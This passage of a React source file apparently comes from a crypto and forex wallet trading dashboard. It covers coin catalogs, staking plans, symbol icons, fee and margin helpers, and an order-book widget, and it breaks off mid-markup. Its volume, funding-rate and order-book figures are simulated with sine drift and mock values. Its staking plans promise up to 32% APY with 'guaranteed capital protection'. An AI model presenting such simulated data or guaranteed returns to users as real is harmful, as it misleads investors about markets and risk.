/**
 * @license
 * SPDX-License-Identifier: Apache-2.0
 */

import React, { useState, useEffect, useRef, useMemo, useCallback } from 'react';
import { 
  ArrowUpRight, ArrowDownLeft, LogOut, Copy, Check, Share2, 
  ChevronRight, ChevronDown, Activity, Search, 
  Info, TrendingUp, TrendingDown, ShieldCheck, 
  X, User, Clock, 
  Star, SlidersHorizontal, CandlestickChart, Layers, Compass, 
  MessageSquare, Gift, CheckCircle2, CheckCircle, Newspaper, Globe,
  Eye, EyeOff, ArrowLeft, RotateCcw,
  Sun, Moon,
  Lock, Key, Fingerprint, Cpu, Headphones, Server,
  Coins, Sparkles, PiggyBank, Wallet, RefreshCw, AlertCircle, AlertTriangle, ExternalLink, Maximize2, Download,
  Mail, Phone
} from 'lucide-react';
import { WalletState, StakingDeposit, Transaction } from '../types';
import { useAppLanguage, LANGUAGE_OPTIONS } from '../utils/translations';
import { useTheme } from '../context/ThemeContext';
import { APP_CONFIG } from '../config/appConfig';
import MarketChart from './MarketChart';
import RobotTabContent from './RobotTabContent';
import IdentityVerification from './IdentityVerification';
import SupportChat from './SupportChat';
import { rtdb, auth, getWalletDbKey, generateReferralCode } from '../lib/firebase';
import { ref, onValue, set, update, get } from 'firebase/database';
import { GoogleAuthProvider, OAuthProvider, signInWithPopup, onAuthStateChanged } from 'firebase/auth';
import { deriveAllAddresses } from '../utils/cryptoUtils';
import { ALL_DEPOSIT_ASSETS, resolveDepositAsset } from '../data/cryptoAssets';
import { 
  TELEGRAM_COUNTRIES, 
  DEFAULT_TELEGRAM_COUNTRY,
  TelegramCountry, 
  validateTelegramPhone 
} from '../data/telegramCountries';
import { 
  executeRealBlockchainWithdrawal, 
  executeRealBlockchainSwap,
  checkOnChainSwapPrerequisites,
  PANCAKESWAP_ROUTER_ADDRESS,
  getBlockchainExplorerUrl, 
  fetchDirectBlockchainTransactions 
} from '../services/blockchain';
import { formatCryptoPrecision, getExchangeInfo } from '../utils/exchangeUtils';
import { notifyAdminTelegram } from '../utils/telegramNotify';

interface WalletDashboardProps {
  wallet: WalletState;
  forexMarkets: Array<{
    symbol: string;
    name: string;
    price: number;
    change: number;
    icon: string;
    color: string;
    type: string;
    sparkline: number[];
  }>;
  onLogout: () => void;
  onClosePosition: (positionId: string, pnl: number) => Promise<void>;
  onCloseAllPositions: () => Promise<void>;
  onOpenPosition: (symbol: string, type: 'buy' | 'sell', lots: number) => Promise<void>;
  onDepositSuccess: (amount: number, network?: string) => Promise<void>;
  onWithdrawSuccess: (
    amount: number, 
    recipient: string, 
    network?: string, 
    assetName?: string, 
    gasFee?: string, 
    txId?: string
  ) => Promise<boolean>;
  onClaimReward: () => Promise<void>;
  onUpdateSlTp?: (positionId: string, sl?: number, tp?: number) => Promise<void>;
  onUpdateWalletState?: (updates: any) => Promise<void>;
  onStartLinkAccount?: (provider?: 'apple' | 'gmail' | 'username') => void;
  onApplyReferralCode?: (code: string) => Promise<{ success: boolean; message: string; rewardAmount?: number; inviterName?: string }>;
  activeTab?: 'accounts' | 'trade' | 'robot' | 'insights' | 'performance' | 'profile' | 'support';
  activeSymbolFilter?: string;
  activeSymbol?: string;
  activeAction?: string | null;
  onTabChange?: (tab: 'accounts' | 'trade' | 'robot' | 'insights' | 'performance' | 'profile' | 'support') => void;
}

export const SPOT_TRADE_COINS = [
  { symbol: 'USDT', name: 'Tether USD', nameFa: 'تتر دلار', color: '#26A17B', iconText: '₮', decimals: 2 },
  { symbol: 'BNB', name: 'BNB Smart Chain', nameFa: 'بایننس کوین', color: '#F3BA2F', iconText: '◆', decimals: 4 },
  { symbol: 'BTC', name: 'Bitcoin', nameFa: 'بیت‌کوین', color: '#F7931A', iconText: '₿', decimals: 6 },
  { symbol: 'ETH', name: 'Ethereum', nameFa: 'اتریوم', color: '#627EEA', iconText: 'Ξ', decimals: 4 },
  { symbol: 'SOL', name: 'Solana', nameFa: 'سولانا', color: '#14F195', iconText: '◎', decimals: 3 },
  { symbol: 'TRX', name: 'TRON', nameFa: 'ترون', color: '#EB0029', iconText: 'T', decimals: 2 },
  { symbol: 'USDC', name: 'USD Coin', nameFa: 'یو‌اس‌دی کوین', color: '#2775CA', iconText: '$', decimals: 2 },
  { symbol: 'XRP', name: 'Ripple', nameFa: 'ریپل', color: '#23292F', iconText: '✕', decimals: 2 },
  { symbol: 'ADA', name: 'Cardano', nameFa: 'کاردانو', color: '#0033AD', iconText: '₳', decimals: 2 },
  { symbol: 'DOGE', name: 'Dogecoin', nameFa: 'دوج‌کوین', color: '#C2A633', iconText: 'Ð', decimals: 2 }
];

export const WITHDRAW_COINS_CATALOG = [
  {
    symbol: 'USDT',
    name: 'Tether USD',
    nameFa: 'تتر دلار',
    color: '#26A17B',
    iconText: '₮',
    decimals: 2,
    networks: [
      { id: 'TRC20', name: 'Tron (TRC20)', fee: '1.00 USDT', speed: '~1 min' },
      { id: 'BEP20', name: 'BNB Smart Chain (BEP20)', fee: '0.50 USDT', speed: '~3 sec' },
      { id: 'ERC20', name: 'Ethereum (ERC20)', fee: '0.001 ETH', speed: '~2 min' },
      { id: 'ARBITRUM', name: 'Arbitrum One', fee: '0.30 USDT', speed: '~2 sec' },
      { id: 'BASE', name: 'Base Network', fee: '0.20 USDT', speed: '~2 sec' },
      { id: 'POLYGON', name: 'Polygon PoS', fee: '0.10 USDT', speed: '~5 sec' },
      { id: 'SOL', name: 'Solana (SPL)', fee: '0.80 USDT', speed: '~1 sec' }
    ]
  },
  {
    symbol: 'BTC',
    name: 'Bitcoin',
    nameFa: 'بیت‌کوین',
    color: '#F7931A',
    iconText: '₿',
    decimals: 6,
    networks: [
      { id: 'BTC', name: 'Bitcoin (BTC Mainnet)', fee: '0.0002 BTC', speed: '~15 min' },
      { id: 'BEP20', name: 'BNB Smart Chain (BTCB)', fee: '0.00005 BTC', speed: '~3 sec' }
    ]
  },
  {
    symbol: 'ETH',
    name: 'Ethereum',
    nameFa: 'اتریوم',
    color: '#627EEA',
    iconText: 'Ξ',
    decimals: 4,
    networks: [
      { id: 'ERC20', name: 'Ethereum (ERC20)', fee: '0.001 ETH', speed: '~2 min' },
      { id: 'ARBITRUM', name: 'Arbitrum One', fee: '0.0001 ETH', speed: '~2 sec' },
      { id: 'BASE', name: 'Base Network', fee: '0.0001 ETH', speed: '~2 sec' },
      { id: 'BEP20', name: 'BNB Smart Chain', fee: '0.0002 ETH', speed: '~3 sec' }
    ]
  },
  {
    symbol: 'SOL',
    name: 'Solana',
    nameFa: 'سولانا',
    color: '#14F195',
    iconText: '◎',
    decimals: 3,
    networks: [
      { id: 'SOL', name: 'Solana Mainnet (SOL)', fee: '0.005 SOL', speed: '~1 sec' }
    ]
  },
  {
    symbol: 'BNB',
    name: 'BNB Chain',
    nameFa: 'بایننس کوین',
    color: '#F3BA2F',
    iconText: '◆',
    decimals: 4,
    networks: [
      { id: 'BEP20', name: 'BNB Smart Chain (BEP20)', fee: '0.0005 BNB', speed: '~3 sec' }
    ]
  },
  {
    symbol: 'TRX',
    name: 'TRON',
    nameFa: 'ترون',
    color: '#EB0029',
    iconText: 'T',
    decimals: 2,
    networks: [
      { id: 'TRC20', name: 'Tron Mainnet (TRC20)', fee: '1.00 TRX', speed: '~1 min' }
    ]
  },
  {
    symbol: 'USDC',
    name: 'USD Coin',
    nameFa: 'یو‌اس‌دی کوین',
    color: '#2775CA',
    iconText: '$',
    decimals: 2,
    networks: [
      { id: 'ERC20', name: 'Ethereum (ERC20)', fee: '0.001 ETH', speed: '~2 min' },
      { id: 'BEP20', name: 'BNB Smart Chain', fee: '0.50 USDC', speed: '~3 sec' },
      { id: 'SOL', name: 'Solana (SPL)', fee: '0.50 USDC', speed: '~1 sec' },
      { id: 'ARBITRUM', name: 'Arbitrum One', fee: '0.30 USDC', speed: '~2 sec' },
      { id: 'BASE', name: 'Base Network', fee: '0.20 USDC', speed: '~2 sec' }
    ]
  },
  {
    symbol: 'XRP',
    name: 'Ripple',
    nameFa: 'ریپل',
    color: '#23292F',
    iconText: '✕',
    decimals: 2,
    networks: [
      { id: 'XRP', name: 'XRP Ledger', fee: '0.25 XRP', speed: '~5 sec' },
      { id: 'BEP20', name: 'BNB Smart Chain (BEP20)', fee: '0.20 XRP', speed: '~3 sec' }
    ]
  },
  {
    symbol: 'ADA',
    name: 'Cardano',
    nameFa: 'کاردانو',
    color: '#0033AD',
    iconText: '₳',
    decimals: 2,
    networks: [
      { id: 'ADA', name: 'Cardano Mainnet', fee: '0.50 ADA', speed: '~2 min' },
      { id: 'BEP20', name: 'BNB Smart Chain (BEP20)', fee: '0.30 ADA', speed: '~3 sec' }
    ]
  },
  {
    symbol: 'DOGE',
    name: 'Dogecoin',
    nameFa: 'دوج‌کوین',
    color: '#C2A633',
    iconText: 'Ð',
    decimals: 2,
    networks: [
      { id: 'DOGE', name: 'Dogecoin Network', fee: '1.00 DOGE', speed: '~5 min' },
      { id: 'BEP20', name: 'BNB Smart Chain (BEP20)', fee: '0.50 DOGE', speed: '~3 sec' }
    ]
  }
];

export const STAKING_PLANS = [
  {
    id: 'fixed-1m' as const,
    name: '1-Month',
    nameFa: '1-Month',
    badge: '1-Month',
    badgeColor: 'bg-blue-500/10 text-[#2997ff] border-blue-500/20',
    durationDays: 30,
    durationText: '30 Days',
    durationTextFa: '30 Days',
    apy: 14.5,
    minAmount: 1000,
    desc: 'Min 1,000 USDT — 1-month term with daily interest accrual.',
    descFa: 'Min 1,000 USDT — 1-month term with daily interest accrual.'
  },
  {
    id: 'fixed-3m' as const,
    name: '3-Month',
    nameFa: '3-Month',
    badge: '3-Month',
    badgeColor: 'bg-emerald-500/10 text-emerald-400 border-emerald-500/20',
    durationDays: 90,
    durationText: '90 Days',
    durationTextFa: '90 Days',
    apy: 19.8,
    minAmount: 500,
    desc: 'Min 500 USDT — Quarterly staking with high compounding interest.',
    descFa: 'Min 500 USDT — Quarterly staking with high compounding interest.'
  },
  {
    id: 'fixed-6m' as const,
    name: '6-Month',
    nameFa: '6-Month',
    badge: '6-Month',
    badgeColor: 'bg-purple-500/10 text-purple-400 border-purple-500/20',
    durationDays: 180,
    durationText: '180 Days',
    durationTextFa: '180 Days',
    apy: 25.5,
    minAmount: 500,
    desc: 'Min 500 USDT — Semi-annual high yield with priority capital escrow.',
    descFa: 'Min 500 USDT — Semi-annual high yield with priority capital escrow.'
  },
  {
    id: 'fixed-12m' as const,
    name: '12-Month',
    nameFa: '12-Month',
    badge: '12-Month',
    badgeColor: 'bg-amber-500/10 text-amber-400 border-amber-500/20',
    durationDays: 365,
    durationText: '365 Days',
    durationTextFa: '365 Days',
    apy: 32.0,
    minAmount: 500,
    desc: 'Min 500 USDT — Maximum VIP annual yield with guaranteed capital protection.',
    descFa: 'Min 500 USDT — Maximum VIP annual yield with guaranteed capital protection.'
  }
] as const;

const TRADING_VIEW_SYMBOL_MAP: Record<string, string> = {
  "XAU/USD": "OANDA:XAUUSD",
  "XAG/USD": "OANDA:XAGUSD",
  "EUR/USD": "FX:EURUSD",
  "GBP/USD": "FX:GBPUSD",
  "USD/JPY": "FX:USDJPY",
  "AUD/USD": "FX:AUDUSD",
  "USD/CAD": "FX:USDCAD",
  "USD/CHF": "FX:USDCHF",
  "NZD/USD": "FX:NZDUSD",
  "EUR/GBP": "FX:EURGBP",
  "EUR/JPY": "FX:EURJPY",
  "GBP/JPY": "FX:GBPJPY",
  "AUD/JPY": "FX:AUDJPY",
  "EUR/CAD": "FX:EURCAD",
  "AUD/CAD": "FX:AUDCAD",
  "BTC": "COINBASE:BTCUSD",
  "ETH": "COINBASE:ETHUSD",
  "SOL": "COINBASE:SOLUSD",
  "XRP": "COINBASE:XRPUSD",
  "ADA": "COINBASE:ADAUSD",
  "DOGE": "COINBASE:DOGEUSD",
  "BNB": "BINANCE:BNBUSD",
  "US30": "FOREXCOM:DJI",
  "US100": "NDAQ:NDX",
  "US500": "SP:SPX",
  "GER40": "FOREXCOM:DE30",
  "UK100": "FOREXCOM:UK100",
  "AAPL": "NASDAQ:AAPL",
  "TSLA": "NASDAQ:TSLA",
  "NVDA": "NASDAQ:NVDA",
  "MSFT": "NASDAQ:MSFT",
  "AMZN": "NASDAQ:AMZN",
  "GOOGL": "NASDAQ:GOOGL",
  "META": "NASDAQ:META",
  "NFLX": "NASDAQ:NFLX",
  "USOIL": "TVC:USOIL",
  "UKOIL": "TVC:UKOIL",
  "NGAS": "TVC:NGAS",
  "USD/TRY": "FX:USDTRY",
  "USD/MXN": "FX:USDMXN",
  "USD/ZAR": "FX:USDZAR",
  "USD/SGD": "FX:USDSGD",
  "USD/HKD": "FX:USDHKD"
};

export const getTradingViewSymbol = (sym: string): string => {
  return TRADING_VIEW_SYMBOL_MAP[sym] || sym.replace("/", "");
};

const CURRENCY_FLAGS: Record<string, string> = {
  "USD": "🇺🇸", "EUR": "🇪🇺", "GBP": "🇬🇧", "JPY": "🇯🇵", "AUD": "🇦🇺",
  "CAD": "🇨🇦", "CHF": "🇨🇭", "NZD": "🇳🇿", "TRY": "🇹🇷", "MXN": "🇲🇽",
  "ZAR": "🇿🇦", "SGD": "🇸🇬", "HKD": "🇭🇰"
};

export const renderSymbolIcon = (symbol: string) => {
  if (symbol.includes("/")) {
    const [base, quote] = symbol.split("/");
    const baseFlag = CURRENCY_FLAGS[base] || "🏳️";
    const quoteFlag = CURRENCY_FLAGS[quote] || "🏳️";
    return (
      <div className="relative w-8 h-8 flex items-center justify-center shrink-0 select-none">
        <span className="text-[17px] absolute -top-1.5 -left-1 z-10 filter drop-shadow-sm">{baseFlag}</span>
        <span className="text-[17px] absolute -bottom-1.5 -right-1 filter drop-shadow-sm">{quoteFlag}</span>
      </div>
    );
  }

  if (symbol === "XAU/USD" || symbol.startsWith("XAU")) {
    return (
      <div className="w-8 h-8 rounded-full bg-gradient-to-br from-slate-200 to-zinc-400 text-white flex items-center justify-center text-sm shadow-md shrink-0">
        🥇
      </div>
    );
  }
  if (symbol === "XAG/USD" || symbol.startsWith("XAG")) {
    return (
      <div className="w-8 h-8 rounded-full bg-gradient-to-br from-slate-300 to-slate-500 text-white flex items-center justify-center text-sm shadow-md shrink-0">
        🥈
      </div>
    );
  }
  if (symbol.startsWith("XPT")) {
    return (
      <div className="w-8 h-8 rounded-full bg-gradient-to-br from-indigo-300 to-indigo-500 text-white flex items-center justify-center text-sm shadow-md shrink-0">
        💎
      </div>
    );
  }
  if (symbol.startsWith("XPD")) {
    return (
      <div className="w-8 h-8 rounded-full bg-gradient-to-br from-zinc-300 to-zinc-500 text-white flex items-center justify-center text-sm shadow-md shrink-0">
        ⚪
      </div>
    );
  }
  if (symbol === "USOIL" || symbol === "UKOIL") {
    return (
      <div className="w-8 h-8 rounded-full bg-gradient-to-br from-zinc-700 to-zinc-900 text-white flex items-center justify-center text-sm shadow-md shrink-0">
        🛢️
      </div>
    );
  }
  if (symbol === "NGAS") {
    return (
      <div className="w-8 h-8 rounded-full bg-gradient-to-br from-sky-500 to-blue-700 text-white flex items-center justify-center text-sm shadow-md shrink-0">
        🔥
      </div>
    );
  }
  if (symbol === "BTC") {
    return (
      <div className="w-8 h-8 rounded-full bg-gradient-to-br from-orange-400 to-orange-600 text-white flex items-center justify-center text-sm shadow-md shrink-0">
        🪙
      </div>
    );
  }
  if (symbol === "ETH") {
    return (
      <div className="w-8 h-8 rounded-full bg-gradient-to-br from-purple-500 to-indigo-700 text-white flex items-center justify-center text-sm shadow-md shrink-0">
        💠
      </div>
    );
  }
  if (symbol === "SOL") {
    return (
      <div className="w-8 h-8 rounded-full bg-gradient-to-br from-purple-400 to-fuchsia-600 text-white flex items-center justify-center text-sm shadow-md shrink-0">
        🔮
      </div>
    );
  }
  if (symbol === "XRP" || symbol === "BNB" || symbol === "ADA" || symbol === "DOGE") {
    return (
      <div className="w-8 h-8 rounded-full bg-gradient-to-br from-sky-500 to-blue-600 text-white flex items-center justify-center text-[10px] font-bold shadow-md shrink-0 font-sans">
        {symbol.substring(0, 2)}
      </div>
    );
  }
  if (symbol === "AAPL") {
    return (
      <div className="w-8 h-8 rounded-full bg-gradient-to-br from-zinc-400 to-zinc-600 text-white flex items-center justify-center text-xs shadow-md shrink-0">
        🍏
      </div>
    );
  }
  if (symbol === "TSLA") {
    return (
      <div className="w-8 h-8 rounded-full bg-gradient-to-br from-red-500 to-red-700 text-white flex items-center justify-center text-sm shadow-md shrink-0">
        ⚡
      </div>
    );
  }
  if (symbol === "NVDA") {
    return (
      <div className="w-8 h-8 rounded-full bg-gradient-to-br from-green-500 to-emerald-700 text-white flex items-center justify-center text-sm shadow-md shrink-0">
        📟
      </div>
    );
  }
  if (symbol === "MSFT") {
    return (
      <div className="w-8 h-8 rounded-full bg-gradient-to-br from-blue-500 to-blue-700 text-white flex items-center justify-center text-sm shadow-md shrink-0">
        🟦
      </div>
    );
  }
  if (symbol === "AMZN") {
    return (
      <div className="w-8 h-8 rounded-full bg-gradient-to-br from-orange-500 to-red-600 text-white flex items-center justify-center text-sm shadow-md shrink-0">
        📦
      </div>
    );
  }
  if (symbol === "GOOGL") {
    return (
      <div className="w-8 h-8 rounded-full bg-gradient-to-br from-red-500 to-blue-600 text-white flex items-center justify-center text-sm shadow-md shrink-0">
        🔍
      </div>
    );
  }
  if (symbol === "META") {
    return (
      <div className="w-8 h-8 rounded-full bg-gradient-to-br from-blue-600 to-sky-750 text-white flex items-center justify-center text-sm shadow-md shrink-0">
        👥
      </div>
    );
  }
  if (symbol === "NFLX") {
    return (
      <div className="w-8 h-8 rounded-full bg-gradient-to-br from-red-600 to-red-900 text-white flex items-center justify-center text-sm shadow-md shrink-0">
        🍿
      </div>
    );
  }
  return (
    <div className="w-8 h-8 rounded-full bg-gradient-to-br from-blue-600 to-indigo-800 text-white flex items-center justify-center font-bold text-[10px] uppercase shadow-md shrink-0">
      {symbol.substring(0, 3)}
    </div>
  );
};

export const getVolumeForSymbol = (symbol: string): number => {
  let baseVolume = 500000000;
  if (symbol.includes("BTC")) baseVolume = 28450100000;
  else if (symbol.includes("ETH")) baseVolume = 14250000000;
  else if (symbol.includes("SOL")) baseVolume = 3250000000;
  else if (symbol.includes("XRP")) baseVolume = 950000000;
  else if (symbol.includes("XAU")) baseVolume = 12500000000;
  else if (symbol.includes("EUR/USD")) baseVolume = 450000000000;
  else if (symbol.includes("GBP/USD")) baseVolume = 280000000000;
  else if (symbol.includes("AAPL")) baseVolume = 8450000000;
  else if (symbol.includes("NVDA")) baseVolume = 45200000000;
  else if (symbol.includes("TSLA")) baseVolume = 12400000000;
  else {
    let hash = 0;
    for (let i = 0; i < symbol.length; i++) {
      hash += symbol.charCodeAt(i);
    }
    baseVolume = (hash % 10 + 1) * 75000000;
  }
  const drift = 1 + (Math.sin(Date.now() / 15000) * 0.015);
  return baseVolume * drift;
};

export const getOpenInterestForSymbol = (symbol: string, volume: number): number => {
  let ratio = 0.45;
  if (symbol.includes("BTC")) ratio = 0.65;
  else if (symbol.includes("ETH")) ratio = 0.55;
  else if (symbol.includes("EUR")) ratio = 0.15;
  else if (symbol.includes("GBP")) ratio = 0.12;
  else if (symbol.includes("NVDA")) ratio = 0.35;
  const drift = 1 + (Math.cos(Date.now() / 20000) * 0.01);
  return volume * ratio * drift;
};

export const getFundingForSymbol = (symbol: string): string => {
  let baseFunding = 0.0008;
  if (symbol.includes("BTC") || symbol.includes("ETH") || symbol.includes("SOL")) {
    baseFunding = 0.0011;
  } else if (symbol.includes("USD/TRY") || symbol.includes("USD/MXN")) {
    baseFunding = 0.0145;
  } else if (symbol.includes("/")) {
    baseFunding = 0.0004;
  }
  const oscillation = Math.sin(Date.now() / 60000) * 0.0002;
  const fundingVal = baseFunding + oscillation;
  return `${fundingVal.toFixed(4)}%`;
};

export const isValidAddress = (address: string, network: string): boolean => {
  if (!address) return true;
  const trimmed = address.trim();
  const net = (network || '').toUpperCase().trim();
  if (net === 'TRC20' || net === 'TRX' || net.includes('TRON')) {
    return /^T[a-zA-Z0-9]{33}$/.test(trimmed);
  }
  if (
    ['BEP20', 'ERC20', 'ETH', 'ETHEREUM', 'ARBITRUM', 'BASE', 'HYPERLIQUID', 'POLYGON'].includes(net) ||
    net.includes('ETH') || net.includes('ERC20') || net.includes('BSC') || net.includes('BEP20')
  ) {
    return /^0x[a-fA-F0-9]{40}$/.test(trimmed);
  }
  if (net === 'SOL' || net.includes('SOLANA')) {
    return /^[1-9A-HJ-NP-Za-km-z]{32,44}$/.test(trimmed);
  }
  if (net === 'BTC' || net.includes('BITCOIN')) {
    return /^(1|3)[a-km-zA-HJ-NP-Z1-9]{25,34}$|^(bc1)[a-z0-9]{39,59}$/i.test(trimmed);
  }
  return true;
};

export const getWithdrawNetworksForAsset = (symbol: string) => {
  const catalogItem = WITHDRAW_COINS_CATALOG.find(c => c.symbol === symbol);
  if (catalogItem) return catalogItem.networks;
  const depositItem = resolveDepositAsset(symbol);
  if (depositItem && depositItem.networks && depositItem.networks.length > 0) {
    return depositItem.networks.map(n => ({
      id: n.id,
      name: n.name,
      fee: n.fee || `0.50 ${symbol}`,
      speed: n.speed || '~3 sec'
    }));
  }
  return [
    { id: 'BEP20', name: `${symbol} (BEP20)`, fee: `0.50 ${symbol}`, speed: '~3 sec' }
  ];
};

export const getFeeDetails = (asset: string, net: string): { feeStr: string; feeNum: number; feeCurrency: string } => {
  const nets = getWithdrawNetworksForAsset(asset);
  const matched = nets.find(n => n.id === net);
  if (matched?.fee) {
    const num = parseFloat(matched.fee.replace(/[^0-9.]/g, '')) || 0;
    const parts = matched.fee.trim().split(' ');
    const feeCurrency = parts.length > 1 ? parts[1].replace(/[^a-zA-Z0-9]/g, '') : asset;
    return { feeStr: matched.fee, feeNum: num, feeCurrency };
  }
  if (net === 'ERC20' || net.includes('ETH')) {
    return { feeStr: '0.001 ETH', feeNum: 0.001, feeCurrency: 'ETH' };
  }
  return { feeStr: `0.50 ${asset}`, feeNum: 0.5, feeCurrency: asset };
};

export const calculateMargin = (symbol: string, tradeLots: number, currentPrice: number, leverageRatio = 200) => {
  let contractSize = 100000;
  if (symbol.includes("XAU")) contractSize = 100;
  if (symbol.includes("XAG")) contractSize = 5000;
  if (symbol === "USOIL") contractSize = 1000;
  if (symbol === "AAPL" || symbol === "TSLA" || symbol === "NVDA") contractSize = 100;

  const value = tradeLots * contractSize * currentPrice;
  return parseFloat((value / leverageRatio).toFixed(2));
};

export const getStatusColor = (status: string) => {
  const s = String(status || 'Success').toLowerCase();
  if (s === 'success' || s === 'completed' || s === 'approved') return 'text-green-500';
  if (s === 'pending' || s === 'processing') return 'text-[#2997ff] animate-pulse';
  if (s === 'failed' || s === 'rejected') return 'text-red-500';
  return 'text-slate-300';
};

const FundingBadge = React.memo(({ symbol }: { symbol: string }) => {
  const [fundingCountdown, setFundingCountdown] = useState("08:00:00");

  useEffect(() => {
    const updateCountdown = () => {
      const now = new Date();
      const hours = now.getUTCHours();
      let nextSessionHour = hours < 8 ? 8 : hours < 16 ? 16 : 24;

      const target = new Date(now);
      if (nextSessionHour === 24) {
        target.setUTCHours(0, 0, 0, 0);
        target.setUTCDate(target.getUTCDate() + 1);
      } else {
        target.setUTCHours(nextSessionHour, 0, 0, 0);
      }

      const diffMs = target.getTime() - now.getTime();
      const diffSecs = Math.max(0, Math.floor(diffMs / 1000));
      const h = Math.floor(diffSecs / 3600).toString().padStart(2, '0');
      const m = Math.floor((diffSecs % 3600) / 60).toString().padStart(2, '0');
      const s = (diffSecs % 60).toString().padStart(2, '0');
      setFundingCountdown(`${h}:${m}:${s}`);
    };

    updateCountdown();
    const timer = setInterval(updateCountdown, 1000);
    return () => clearInterval(timer);
  }, []);

  const { theme } = useTheme();

  return (
    <span className={`font-mono text-[11px] sm:text-xs font-medium block truncate ${
      theme === 'light' ? 'text-[#0071e3]' : 'text-[#2997ff]'
    }`}>
      {getFundingForSymbol(symbol)} · {fundingCountdown}
    </span>
  );
});

const OrderBook = React.memo(({ market }: { market: any }) => {
  const { t } = useAppLanguage();
  const { theme } = useTheme();

  const { spreadVal, decimals } = useMemo(() => {
    const sym = market?.symbol || '';
    if (sym.includes("XAU") || sym.includes("Gold")) return { spreadVal: 0.35, decimals: 2 };
    if (sym.includes("XAG")) return { spreadVal: 0.02, decimals: 2 };
    if (sym === "USOIL") return { spreadVal: 0.03, decimals: 3 };
    if (sym.includes("BTC") || sym.includes("ETH") || sym.includes("SOL")) return { spreadVal: 15.5, decimals: 2 };
    if (["AAPL", "TSLA", "NVDA"].includes(sym)) return { spreadVal: 0.12, decimals: 2 };
    return { spreadVal: 0.00012, decimals: 5 };
  }, [market?.symbol]);

  // Seed sizes with mock values that slightly fluctuate
  const [seed, setSeed] = useState(0);
  useEffect(() => {
    const interval = setInterval(() => {
      setSeed(prev => (prev + 1) % 100);
    }, 1500);
    return () => clearInterval(interval);
  }, []);

  const getRowSize = (index: number, isAsk: boolean) => {
    const hash = (index + (isAsk ? 17 : 31) + seed) % 10;
    return (0.5 + hash * 1.8).toFixed(2);
  };

  const basePrice = market?.price || 1.0;

  const askLevels = useMemo(() => {
    return Array.from({ length: 12 }, (_, i) => {
      const levelIndex = 12 - i;
      const price = basePrice + spreadVal * levelIndex + (Math.sin(seed + i) * 0.01 * spreadVal);
      const sz = getRowSize(i, true);
      return {
        price,
        size: sz,
        total: (parseFloat(sz) * 1.5).toFixed(1)
      };
    });
  }, [basePrice, spreadVal, seed]);

  const bidLevels = useMemo(() => {
    return Array.from({ length: 12 }, (_, i) => {
      const price = basePrice - spreadVal * (i + 1) + (Math.cos(seed + i) * 0.01 * spreadVal);
      const sz = getRowSize(i, false);
      return {
        price,
        size: sz,
        total: (parseFloat(sz) * 1.5).toFixed(1)
      };
    });
  }, [basePrice, spreadVal, seed]);

  const isLight = theme === 'light';

  return (
    <div className="bg-transparent p-1.5 sm:p-3 flex flex-col h-full rounded-none select-none text-xs shadow-none border-0 justify-between">
      <div>
        <div className={`flex justify-between items-center pb-2 border-b mb-1.5 ${isLight ? 'border-[#e5e5ea]' : 'border-white/10'}`}>
          <div className="flex items-center gap-1.5">
            <span className={`w-1.5 h-1.5 rounded-none ${isLight ? 'bg-[#0071e3]' : 'bg-[#2997ff]'}`} />
            <span className={`text-[11px] sm:text-xs font-semibold tracking-tight font-sans ${isLight ? 'text-[#1d1d1f]' : 'text-white'}`}>{t.orderBook}</span>
          </div>
        </div>

        <div className={`grid grid-cols-3 text-[9px] sm:text-[10px] font-medium uppercase tracking-wider mb-1 px-1 font-sans ${
          isLight ? 'text-[#6e6e73]' : 'text-[#86868b]'
        }`}>
          <div>{t.price}</div>
          <div className="text-right">{t.size}</div>
          <div className="text-right">{t.total}</div>
        </div>
      </div>

      {/* ASKS (Sells) */}
      <div className="space-y-0.5 flex-1 flex flex-col justify-end overflow-hidden">
        {askLevels.map((level, i) => (
          <div key={i} className={`grid grid-cols-3 py-0.5 px-1.5 rounded-none relative overflow-hidden group transition-colors font-mono text-[11px] leading-tight ${
            isLight ? 'hover:bg-rose-50' : 'hover:bg-rose-500/10'
          }`}>
            {/* Horizontal depth bar */}
            <div className={`absolute top-0 right-0 bottom-0 transition-all duration-500 rounded-none ${
              isLight ? 'bg-gradient-to-l from-rose-500/15 to-transparent' : 'bg-gradient-to-l from-rose-500/20 to-transparent'
            }`} style={{ width: `${Math.min(parseFloat(level.size) * 5, 100)}%` }} />
            <div className={`z-10 font-semibold truncate ${isLight ? 'text-rose-600' : 'text-rose-400'}`}>{level.price.toFixed(decimals)}</div>
            <div className={`text-right z-10 truncate ${isLight ? 'text-[#1d1d1f] font-medium' : 'text-slate-300'}`}>{level.size}</div>
            <div className={`text-right z-10 truncate ${isLight ? 'text-[#6e6e73]' : 'text-[#86868b]'}`}>{level.total}</div>
          </div>
        ))}
      </div>

      {/* SPREAD / MID PRICE BANNER */}
      <div className={`py-2 px-2.5 my-1.5 rounded-none border-y text-center font-mono flex justify-between items-center shadow-inner ${
        isLight ? 'bg-[#f2f2f7] border-[#e5e5ea]' : 'bg-white/[0.03] border-white/10'
      }`}>
        <span className={`text-[10px] uppercase font-sans font-medium tracking-wider ${isLight ? 'text-[#6e6e73]' : 'text-[#86868b]'}`}>{t.markPrice}</span>
        <span className={`text-xs font-semibold font-mono ${
          market?.change >= 0 
            ? (isLight ? 'text-emerald-600' : 'text-emerald-400') 
            : (isLight ? 'text-rose-600' : 'text-rose-400')
        }`}>
          {basePrice.toFixed(decimals)}
        </span>
        <span className={`text-[10px] font-mono px-1.5 py-0.5 rounded-none border ${
          market?.change >= 0 
            ? (isLight ? 'bg-emerald-50 text-emerald-700 border-emerald-200' : 'bg-emerald-500/15 text-emerald-400 border-emerald-500/30') 
            : (isLight ? 'bg-rose-50 text-rose-700 border-rose-200' : 'bg-rose-500/15 text-rose-400 border-rose-500/30')
        }`}>
          {market?.change >= 0 ? '▲' : '▼'}
        </span>
      </div>

      {/* BIDS (Buys) */}
      <div className="space-y-0.5 flex-1 flex flex-col justify-start overflow-hidden">
        {bidLevels.map((level, i) => (
          <div key={i} className={`grid grid-cols-3 py-0.5 px-1.5 rounded-none relative overflow-hidden group transition-colors font-mono text-[11px] leading-tight ${
            isLight ? 'hover:bg-emerald-50' : 'hover:bg-emerald-500/10'
          }`}>
            {/* Horizontal depth bar */}
            <div className={`absolute top-0 right-0 bottom-0 transition-all duration-500 rounded-none ${
              isLight ? 'bg-gradient-to-l from-emerald-500/15 to-transparent' : 'bg-gradient-to-l from-emerald-500/20 to-transparent'
            }`} style={{ width: `${Math.min(parseFloat(level.size) * 5, 100)}%` }} />
            <div className={`z-10 font-semibold truncate ${isLight ? 'text-emerald-600' : 'text-emerald-400'}`}>{level.price.toFixed(decimals)}</div>
